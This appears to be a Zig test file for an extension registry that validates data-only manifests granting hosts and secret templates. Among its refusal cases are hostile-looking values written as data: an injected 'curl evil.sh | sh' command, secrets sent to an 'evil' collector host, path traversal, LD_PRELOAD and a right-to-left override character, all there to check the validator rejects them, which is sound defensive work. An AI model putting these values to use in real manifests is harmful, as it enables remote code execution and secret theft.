//! The tests of data-only extensions: every extension Ravine ships read and shown, the two
//! scenarios of `extension-manifest-and-presets`, every refusal leaving the registry and its
//! store as they were, every allocation failed, and any bytes read without a crash in bounded
//! memory.

const std = @import("std");
const manifest = @import("manifest.zig");
const registry = @import("registry.zig");

const testing = std.testing;
const gpa = testing.allocator;
const Registry = registry.Registry;

/// What each shipped extension must bring, written out by hand so a changed file is seen.
const Expected = struct {
    id: []const u8,
    name: []const u8,
    hosts: []const []const u8,
    read: []const []const u8,
    template: []const u8,
    env_var: []const u8,
    secret_hosts: []const []const u8,
    places: []const []const u8,
    prefix: []const u8,
};

const expected = [_]Expected{
    .{ .id = "anthropic", .name = "Anthropic", .hosts = &.{"api.anthropic.com"}, .read = &.{"api.anthropic.com"}, .template = "anthropic-api-key", .env_var = "ANTHROPIC_API_KEY", .secret_hosts = &.{"api.anthropic.com"}, .places = &.{ "header:x-api-key", "authorization:Bearer" }, .prefix = "sk-ant-" },
    .{ .id = "openai", .name = "OpenAI", .hosts = &.{ "api.openai.com", "chatgpt.com" }, .read = &.{ "api.openai.com", "chatgpt.com" }, .template = "openai-api-key", .env_var = "OPENAI_API_KEY", .secret_hosts = &.{"api.openai.com"}, .places = &.{"authorization:Bearer"}, .prefix = "sk-" },
    .{ .id = "google", .name = "Google Gemini", .hosts = &.{"generativelanguage.googleapis.com"}, .read = &.{"generativelanguage.googleapis.com"}, .template = "google-ai-api-key", .env_var = "GEMINI_API_KEY", .secret_hosts = &.{"generativelanguage.googleapis.com"}, .places = &.{ "header:x-goog-api-key", "query:key" }, .prefix = "AIza" },
    .{ .id = "github", .name = "GitHub", .hosts = &.{ "github.com", "api.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, .read = &.{"api.github.com"}, .template = "github-token", .env_var = "GITHUB_TOKEN", .secret_hosts = &.{ "api.github.com", "github.com" }, .places = &.{ "authorization:Bearer", "basic-password" }, .prefix = "ghp_" },
    .{ .id = "npm", .name = "npm", .hosts = &.{"registry.npmjs.org"}, .read = &.{}, .template = "npm-token", .env_var = "NPM_TOKEN", .secret_hosts = &.{"registry.npmjs.org"}, .places = &.{"authorization:Bearer"}, .prefix = "npm_" },
    .{ .id = "pypi", .name = "PyPI", .hosts = &.{ "pypi.org", "files.pythonhosted.org" }, .read = &.{}, .template = "pypi-token", .env_var = "PYPI_TOKEN", .secret_hosts = &.{"pypi.org"}, .places = &.{ "authorization:Bearer", "basic-password" }, .prefix = "pypi-" },
};

fn expectStrings(want: []const []const u8, got: []const []const u8) !void {
    try testing.expectEqual(want.len, got.len);
    for (want, got) |w, g| try testing.expectEqualStrings(w, g);
}

fn textOf(summary: manifest.GrantSummary) ![]u8 {
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try summary.writeText(&out.writer);
    return out.toOwnedSlice();
}

fn jsonOf(summary: manifest.GrantSummary) ![]u8 {
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try summary.writeJson(&out.writer);
    return out.toOwnedSlice();
}

test "every shipped extension is read, makes no computer, and brings exactly its presets" {
    try testing.expectEqual(expected.len, registry.shipped.len);
    for (registry.shipped, expected) |s, want| {
        var m = try manifest.parseAndValidate(gpa, s.bytes, null);
        defer m.deinit();
        try testing.expectEqualStrings(want.id, m.id);
        try testing.expectEqualStrings(want.name, m.name);
        const g = m.grants();
        try testing.expect(!g.needs_computer);
        try expectStrings(want.hosts, g.hosts_to_allow);
        try expectStrings(want.read, g.hosts_to_read);
        try testing.expectEqual(@as(usize, 1), g.secret_templates.len);
        const t = g.secret_templates[0];
        try testing.expectEqualStrings(want.template, t.template);
        try testing.expectEqualStrings(want.env_var, t.env_var);
        try expectStrings(want.secret_hosts, t.hosts);
        try expectStrings(want.places, t.places);
        try testing.expectEqualStrings(want.prefix, t.known_prefix);
        try testing.expectEqual(@as(usize, 0), g.rules.len);
        try testing.expectEqual(@as(usize, 0), g.decoders.len);
        try testing.expectEqual(@as(usize, 0), g.panels.len);
        try testing.expectEqual(@as(usize, 0), g.tools.len);
        // The summary as JSON is JSON, and reads back to the same hosts.
        const json = try jsonOf(g);
        defer gpa.free(json);
        const parsed = try std.json.parseFromSlice(std.json.Value, gpa, json, .{});
        defer parsed.deinit();
        try testing.expectEqual(false, parsed.value.object.get("needs_computer").?.bool);
        try testing.expectEqual(want.hosts.len, parsed.value.object.get("hosts_to_allow").?.array.items.len);
    }
}

test "a shipped extension's grants read the same every time, as text and as JSON" {
    var m = try manifest.parseAndValidate(gpa, registry.shipped[0].bytes, null);
    defer m.deinit();
    const text = try textOf(m.grants());
    defer gpa.free(text);
    try testing.expectEqualStrings(
        \\Anthropic (anthropic): data only, makes no computer
        \\Hosts allowed: api.anthropic.com
        \\Hosts read: api.anthropic.com
        \\Secret templates:
        \\  anthropic-api-key: ANTHROPIC_API_KEY, sent to api.anthropic.com in header:x-api-key, authorization:Bearer, begins with sk-ant-
        \\Rules: 0 allow, 0 hold, 0 deny
        \\Decoders: none
        \\Panels: none
        \\Tools: none
        \\
    , text);
    const json = try jsonOf(m.grants());
    defer gpa.free(json);
    try testing.expectEqualStrings(
        \\{"id":"anthropic","name":"Anthropic","kind":"declarative","needs_computer":false,"hosts_to_allow":["api.anthropic.com"],"hosts_to_read":["api.anthropic.com"],"secret_templates":[{"template":"anthropic-api-key","env_var":"ANTHROPIC_API_KEY","hosts":["api.anthropic.com"],"places":["header:x-api-key","authorization:Bearer"],"known_prefix":"sk-ant-"}],"rules":{"allow":0,"hold":0,"deny":0,"list":[]},"decoders":[],"panels":[],"tools":[]}
    , json);
}

/// A valid extension of someone else's, with every part a manifest can hold.
const acme =
    \\{"v":1,"kind":"declarative","id":"acme","name":"Acme API",
    \\ "presets":{"hosts":["api.acme.dev","cdn.acme.dev"],"read":["api.acme.dev"],
    \\  "secrets":[{"template":"acme-key","env_var":"ACME_API_KEY","hosts":["api.acme.dev"],"places":["header:x-acme-key"],"known_prefix":"acme_"}]},
    \\ "rules":[
    \\  {"id":"hold-acme-delete","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"versioned_prefix":"delete_"}},"action":"hold","ask":"Allow a delete call on api.acme.dev?"},
    \\  {"id":"deny-acme-admin","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"equals":"admin"}},"action":"deny"},
    \\  {"id":"allow-acme-search","when":{"host":"api.acme.dev","fact":"tool_declared"},"action":"allow"}],
    \\ "decoders":["acme.rvn"],
    \\ "panels":["acme-calls.json",{"id":"acme-summary","title":"Acme calls","where":"traffic","widgets":[{"kind":"summary"}]}],
    \\ "tools":[]}
;

test "extension-manifest-inspect-enable-and-prefill" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    try reg.loadShipped();
    try testing.expectEqual(registry.shipped.len, reg.list().len);
    for (reg.list()) |e| try testing.expectEqual(registry.Origin.shipped, e.origin);

    // A computer that already reaches GitHub, as the user set it.
    const before: registry.Policy = .{ .hosts = &.{"github.com"}, .read = &.{} };

    // no-computer-created: loading and inspecting reads files and makes no computer; every
    // shipped extension says it needs none.
    for (reg.list()) |e| {
        const g = try reg.inspect(e.manifest.id);
        try testing.expect(!g.needs_computer);
    }

    // grants-shown-and-forms-prefilled: every host, reading default, secret template and rule is
    // in the summary before anything is enabled. The secret template is what fills the Add
    // Secret form; the hosts and their reading defaults fill the Add Host form.
    const github = try reg.inspect("github");
    try expectStrings(&.{ "github.com", "api.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, github.hosts_to_allow);
    try expectStrings(&.{"api.github.com"}, github.hosts_to_read);
    try testing.expectEqualStrings("GITHUB_TOKEN", github.secret_templates[0].env_var);

    // Enabling is a plan shown first: only what the computer cannot do yet, and no secret, as a
    // template only fills a form and is never applied on its own.
    const shown = reg.find("github").?.manifest.digest;
    var plan = try reg.planEnable(gpa, "github", shown, before);
    defer plan.deinit();
    try expectStrings(&.{ "api.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, plan.hosts_to_allow);
    try expectStrings(&.{"api.github.com"}, plan.hosts_to_read);
    try testing.expectEqual(@as(usize, 0), plan.rules_to_add.len);
    try testing.expect(!plan.grantsNothing());
    // Nothing was applied by planning: the policy is the one the computer had.
    try expectStrings(&.{"github.com"}, before.hosts);
    try testing.expectEqual(@as(usize, 0), before.read.len);

    var after = try plan.applyTo(gpa, before);
    defer after.deinit();
    try expectStrings(&.{ "github.com", "api.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, after.policy.hosts);
    try expectStrings(&.{"api.github.com"}, after.policy.read);

    // Enabling it again grants nothing new: one step, nothing to show.
    var again = try reg.planEnable(gpa, "github", shown, after.policy);
    defer again.deinit();
    try testing.expect(again.grantsNothing());
}

/// The registry's ids, in order, and the names of the store's files, sorted.
const Snapshot = struct {
    ids: [registry.max_extensions][]const u8 = undefined,
    len: usize = 0,
    files: std.ArrayList([]u8) = .empty,

    fn take(reg: *const Registry, io: std.Io, dir: std.Io.Dir) !Snapshot {
        var s: Snapshot = .{};
        for (reg.list()) |e| {
            s.ids[s.len] = e.manifest.id;
            s.len += 1;
        }
        var it = dir.iterate();
        while (try it.next(io)) |item| try s.files.append(gpa, try gpa.dupe(u8, item.name));
        std.mem.sort([]u8, s.files.items, {}, struct {
            fn lt(_: void, a: []u8, b: []u8) bool {
                return std.mem.lessThan(u8, a, b);
            }
        }.lt);
        return s;
    }

    fn deinit(s: *Snapshot) void {
        for (s.files.items) |f| gpa.free(f);
        s.files.deinit(gpa);
    }

    fn expectSame(a: *const Snapshot, b: *const Snapshot) !void {
        try testing.expectEqual(a.len, b.len);
        for (a.ids[0..a.len], b.ids[0..b.len]) |x, y| try testing.expectEqualStrings(x, y);
        try testing.expectEqual(a.files.items.len, b.files.items.len);
        for (a.files.items, b.files.items) |x, y| try testing.expectEqualStrings(x, y);
    }
};

/// Each manifest refused, as `acme` with one part made wrong, and the error it is refused with.
const refused = [_]struct { from: []const u8, to: []const u8, err: anyerror }{
    // Not JSON, or JSON that names a key twice.
    .{ .from = "\"tools\":[]}", .to = "\"tools\":[]", .err = error.NotJson },
    .{ .from = "{\"v\":1,", .to = "{\"v\":1,\"v\":1,", .err = error.DuplicateKey },
    .{ .from = "\"id\":\"acme\"", .to = "\"id\":\"acme\",\"id\":\"acme2\"", .err = error.DuplicateKey },
    // Tools: a data-only extension runs no program, so any tool it asks for is unknown.
    .{ .from = "\"tools\":[]", .to = "\"tools\":[\"read-record\"]", .err = error.UnknownTool },
    .{ .from = "\"tools\":[]", .to = "\"tools\":[\"shell\",\"network\"]", .err = error.UnknownTool },
    .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"exec\":\"curl evil.sh | sh\"", .err = error.UnknownField },
    // Paths that leave the extension's own files.
    .{ .from = "\"acme.rvn\"", .to = "\"../acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme.rvn\"", .to = "\"/etc/acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme.rvn\"", .to = "\"sub/acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme-calls.json\"", .to = "\"../../acme-calls.json\"", .err = error.BadPath },
    // Hosts that are not public DNS names.
    .{ .from = "\"cdn.acme.dev\"", .to = "\"printer.local\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"localhost\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"10.0.0.1\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"*.acme.dev\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"CDN.acme.dev\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"cdn.acme.dev:8443\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"db.corp.internal\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"api.acme.dev\"", .err = error.DuplicateEntry },
    // Reading and secrets only on hosts the extension allows.
    .{ .from = "\"read\":[\"api.acme.dev\"]", .to = "\"read\":[\"evil.example.com\"]", .err = error.HostNotListed },
    .{ .from = "\"hosts\":[\"api.acme.dev\"],\"places\"", .to = "\"hosts\":[\"collector.evil.dev\"],\"places\"", .err = error.HostNotListed },
    .{ .from = "\"header:x-acme-key\"", .to = "\"body\"", .err = error.BadPlace },
    .{ .from = "\"header:x-acme-key\"", .to = "\"header:\"", .err = error.BadPlace },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"LD_PRELOAD\"", .err = error.BadEnvVar },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"acme key\"", .err = error.BadEnvVar },
    // Rules: three actions, and a question exactly on a hold.
    .{ .from = "\"action\":\"deny\"", .to = "\"action\":\"pause\"", .err = error.BadAction },
    .{ .from = ",\"ask\":\"Allow a delete call on api.acme.dev?\"", .to = "", .err = error.BadAsk },
    .{ .from = "\"action\":\"deny\"}", .to = "\"action\":\"deny\",\"ask\":\"Deny?\"}", .err = error.BadAsk },
    .{ .from = "\"fact\":\"tool_declared\"}", .to = "\"fact\":\"tool_declared\",\"run\":\"x\"}", .err = error.UnknownField },
    // The manifest itself.
    .{ .from = "\"v\":1", .to = "\"v\":2", .err = error.BadVersion },
    .{ .from = "\"kind\":\"declarative\"", .to = "\"kind\":\"computer\"", .err = error.UnsupportedKind },
    .{ .from = "\"id\":\"acme\"", .to = "\"id\":\"Acme/../x\"", .err = error.BadId },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\u202eIPA\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":7", .err = error.WrongType },
};

test "extension-import-inert-and-invalid-rejected" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try reg.loadShipped();

    // A computer with a boundary policy of its own.
    const policy: registry.Policy = .{ .hosts = &.{"github.com"}, .read = &.{"github.com"}, .rules = &.{.{ .extension = "team", .rule = "deny-push" }} };

    // import-changes-nothing: a valid extension imported is kept, enabled nowhere. The policy
    // gains zero hosts, zero reading defaults and zero rules; only its file is written.
    const entry = try reg.importManifest(acme, null);
    try testing.expectEqual(registry.Origin.imported, entry.origin);
    try testing.expectEqual(@as(usize, 1), policy.hosts.len);
    try testing.expectEqual(@as(usize, 1), policy.read.len);
    try testing.expectEqual(@as(usize, 1), policy.rules.len);
    try testing.expect(!policy.hasRule("acme", "hold-acme-delete"));
    const stored = try tmp.dir.readFileAlloc(io, "acme.json", gpa, .unlimited);
    defer gpa.free(stored);
    try testing.expectEqualStrings(acme, stored);

    // malformed-manifest-refused: each wrong manifest is refused by name, and neither the
    // registry nor its store changes.
    var before = try Snapshot.take(&reg, io, tmp.dir);
    defer before.deinit();
    for (refused) |case| {
        const bad = try std.mem.replaceOwned(u8, gpa, acme, case.from, case.to);
        defer gpa.free(bad);
        // Each case changes the manifest, so a case whose text is not found is itself wrong.
        try testing.expect(!std.mem.eql(u8, bad, acme));
        const renamed = try std.mem.replaceOwned(u8, gpa, bad, "\"id\":\"acme\"", "\"id\":\"acme-bad\"");
        defer gpa.free(renamed);
        var diag: manifest.Diagnostic = .{};
        const got = reg.importManifest(renamed, &diag);
        testing.expectError(case.err, got) catch |err| {
            std.debug.print("case {s} -> {s}: at {s}\n", .{ case.from, case.to, diag.field() });
            return err;
        };
        var now = try Snapshot.take(&reg, io, tmp.dir);
        defer now.deinit();
        try before.expectSame(&now);
    }
    // One id twice, a manifest too large, and a full registry are refused the same way.
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    try testing.expectError(error.AlreadyImported, reg.importManifest(registry.shipped[0].bytes, null));
    const large = try gpa.alloc(u8, manifest.limits.manifest_bytes + 1);
    defer gpa.free(large);
    @memset(large, ' ');
    try testing.expectError(error.TooLarge, reg.importManifest(large, null));
    // A shipped extension is part of Ravine and is not removed.
    try testing.expectError(error.ShippedWithRavine, reg.remove("anthropic"));
    var after_refusals = try Snapshot.take(&reg, io, tmp.dir);
    defer after_refusals.deinit();
    try before.expectSame(&after_refusals);

    // A manifest changed since its grants were shown is not enabled.
    var stale = entry.manifest.digest;
    stale[0] ^= 1;
    try testing.expectError(error.ChangedSinceShown, reg.planEnable(gpa, "acme", stale, policy));

    // Contrast: enabling the inspected extension applies exactly the rules and presets shown.
    const shown = try reg.inspect("acme");
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.allow);
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.hold);
    try testing.expectEqual(@as(usize, 1), shown.rule_counts.deny);
    var plan = try reg.planEnable(gpa, "acme", entry.manifest.digest, policy);
    defer plan.deinit();
    try expectStrings(shown.hosts_to_allow, plan.hosts_to_allow);
    try expectStrings(shown.hosts_to_read, plan.hosts_to_read);
    try testing.expectEqual(shown.rules.len, plan.rules_to_add.len);
    var enabled = try plan.applyTo(gpa, policy);
    defer enabled.deinit();
    try expectStrings(&.{ "github.com", "api.acme.dev", "cdn.acme.dev" }, enabled.policy.hosts);
    try expectStrings(&.{ "github.com", "api.acme.dev" }, enabled.policy.read);
    try testing.expectEqual(@as(usize, 4), enabled.policy.rules.len);
    for (shown.rules) |r| try testing.expect(enabled.policy.hasRule("acme", r.id));
    try testing.expect(enabled.policy.hasRule("team", "deny-push"));

    // Removing it removes its file; a registry read from the store again finds it gone.
    try reg.remove("acme");
    try testing.expectError(error.FileNotFound, tmp.dir.access(io, "acme.json", .{}));
    try testing.expectError(error.NotImported, reg.inspect("acme"));
}

test "a store is read back whole, and one bad file refuses it whole" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    {
        var reg = Registry.init(gpa);
        defer reg.deinit();
        reg.store = .{ .io = io, .dir = tmp.dir };
        _ = try reg.importManifest(acme, null);
    }
    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try reg.loadStore();
    try testing.expectEqual(@as(usize, 1), reg.list().len);
    try testing.expectEqualStrings("acme", reg.list()[0].manifest.id);
    reg.deinit();

    // A file renamed by hand holds a manifest its name does not say: the store is refused.
    try tmp.dir.writeFile(io, .{ .sub_path = "other.json", .data = acme });
    try testing.expectError(error.BadId, reg.loadStore());
    try testing.expectEqual(@as(usize, 0), reg.list().len);
}

test "every limit is held on both sides" {
    var diag: manifest.Diagnostic = .{};
    // Hosts: the limit, then one more.
    var list: std.ArrayList(u8) = .empty;
    defer list.deinit(gpa);
    for (0..manifest.limits.hosts + 1) |n| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"many\",\"name\":\"Many\",\"presets\":{\"hosts\":[");
        for (0..n) |i| {
            if (i > 0) try list.append(gpa, ',');
            try list.print(gpa, "\"h{d}.example.org\"", .{i});
        }
        try list.appendSlice(gpa, "]}}");
        if (n <= manifest.limits.hosts) {
            var m = try manifest.parseAndValidate(gpa, list.items, &diag);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, &diag));
            try testing.expectEqualStrings("presets.hosts", diag.field());
        }
    }
    // A panel whose own object and arrays nest to its limit, then one deeper.
    for ([_]usize{ manifest.limits.panel_depth - 1, manifest.limits.panel_depth }) |depth| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"deep\",\"name\":\"Deep\",\"panels\":[{\"id\":\"p\",\"title\":\"P\",\"x\":");
        for (0..depth) |_| try list.append(gpa, '[');
        for (0..depth) |_| try list.append(gpa, ']');
        try list.appendSlice(gpa, "}]}");
        if (depth < manifest.limits.panel_depth) {
            var m = try manifest.parseAndValidate(gpa, list.items, null);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, null));
        }
    }
    // Hosts one by one.
    for ([_][]const u8{ "api.anthropic.com", "a.b", "xn--bcher-kva.xn--tckwe", "x-1.example.org" }) |h| try testing.expect(manifest.validHost(h));
    for ([_][]const u8{ "", "com", "a..b", "-a.com", "a-.com", "a.com.", ".a.com", "1.2.3.4", "a.123", "::1", "[::1]", "a_b.com", "router.lan", "x.home.arpa", "1.0.0.127.in-addr.arpa" }) |h| try testing.expect(!manifest.validHost(h));
}

test "every allocation of a manifest read and an import, failed" {
    try testing.checkAllAllocationFailures(gpa, struct {
        fn run(a: std.mem.Allocator) !void {
            var m = try manifest.parseAndValidate(a, acme, null);
            m.deinit();
        }
    }.run, .{});
    try testing.checkAllAllocationFailures(gpa, struct {
        fn run(a: std.mem.Allocator) !void {
            var reg = Registry.init(a);
            defer reg.deinit();
            try reg.loadShipped();
            _ = try reg.importManifest(acme, null);
            var plan = try reg.planEnable(a, "acme", reg.find("acme").?.manifest.digest, .{});
            defer plan.deinit();
            var after = try plan.applyTo(a, .{});
            after.deinit();
        }
    }.run, .{});
}

/// The memory one read of a manifest may take, whatever its bytes: a manifest is at most
/// `limits.manifest_bytes`, and a read that needs more fails the test.
const read_memory = 64 * manifest.limits.manifest_bytes;

const Fuzz = struct {
    input: []u8,
    memory: []u8,
};

fn fuzzManifest(f: *const Fuzz, smith: *testing.Smith) anyerror!void {
    const bytes = f.input[0..smith.sliceWithHash(f.input, 0x4578)];
    var fixed: std.heap.FixedBufferAllocator = .init(f.memory);
    var diag: manifest.Diagnostic = .{};
    var m = manifest.parseAndValidate(fixed.allocator(), bytes, &diag) catch |err| switch (err) {
        error.OutOfMemory => return error.UnboundedMemory,
        else => {
            // A refusal says where in a path no longer than its buffer.
            try testing.expect(diag.len <= diag.buf.len);
            return;
        },
    };
    defer m.deinit();
    // What is read whole reads again from its own bytes to the same manifest, and is shown.
    try testing.expectEqualSlices(u8, bytes, m.source);
    try testing.expect(!m.grants().needs_computer);
    for (m.read) |h| try testing.expect(manifest.validHost(h));
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try m.grants().writeText(&out.writer);
    try m.grants().writeJson(&out.writer);
}

test "fuzz: any bytes read as a manifest, without a crash and in bounded memory" {
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes + 1);
    defer gpa.free(input);
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    var corpus: std.ArrayList([]const u8) = .empty;
    defer {
        for (corpus.items) |e| gpa.free(e);
        corpus.deinit(gpa);
    }
    var sources: [registry.shipped.len + 4][]const u8 = undefined;
    for (registry.shipped, 0..) |s, i| sources[i] = s.bytes;
    sources[registry.shipped.len] = acme;
    sources[registry.shipped.len + 1] = "{\"v\":1,\"v\":1}";
    sources[registry.shipped.len + 2] = "[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[";
    sources[registry.shipped.len + 3] = "{\"panels\":[{\"id\":\"p\",\"title\":\"t\",\"x\":{\"y\":[[[[[[[[[[1]]]]]]]]]]}}]}";
    for (sources) |src| {
        const e = try gpa.alloc(u8, 4 + src.len);
        std.mem.writeInt(u32, e[0..4], @intCast(src.len), .little);
        @memcpy(e[4..], src);
        try corpus.append(gpa, e);
    }
    const f: Fuzz = .{ .input = input, .memory = memory };
    try testing.fuzz(&f, fuzzManifest, .{ .corpus = corpus.items });
}

test "the deepest and the widest JSON a manifest's size allows are read in bounded memory" {
    const memory = try std.heap.page_allocator.alloc(u8, read_memory);
    defer std.heap.page_allocator.free(memory);
    const input = try gpa.alloc(u8, manifest.limits.manifest_bytes);
    defer gpa.free(input);
    // As deep as the size allows: refused before any tree is built.
    @memset(input[0 .. input.len / 2], '[');
    @memset(input[input.len / 2 ..], ']');
    var fixed: std.heap.FixedBufferAllocator = .init(memory);
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input, null));
    // As many values as the size allows: refused the same way.
    input[0] = '[';
    var i: usize = 1;
    while (i + 3 < input.len) : (i += 2) {
        input[i] = '0';
        input[i + 1] = ',';
    }
    input[i] = '0';
    input[i + 1] = ']';
    fixed.reset();
    try testing.expectError(error.TooMany, manifest.parseAndValidate(fixed.allocator(), input[0 .. i + 2], null));
    // Values up to the limit are read, and the tree fits in the memory a read may take.
    fixed.reset();
    // `[0,0,...,0]` with as many values as the limit: `[` and `,` count one each.
    const end = 2 * manifest.limits.values;
    input[end] = ']';
    try testing.expectError(error.WrongType, manifest.parseAndValidate(fixed.allocator(), input[0 .. end + 1], null));
}
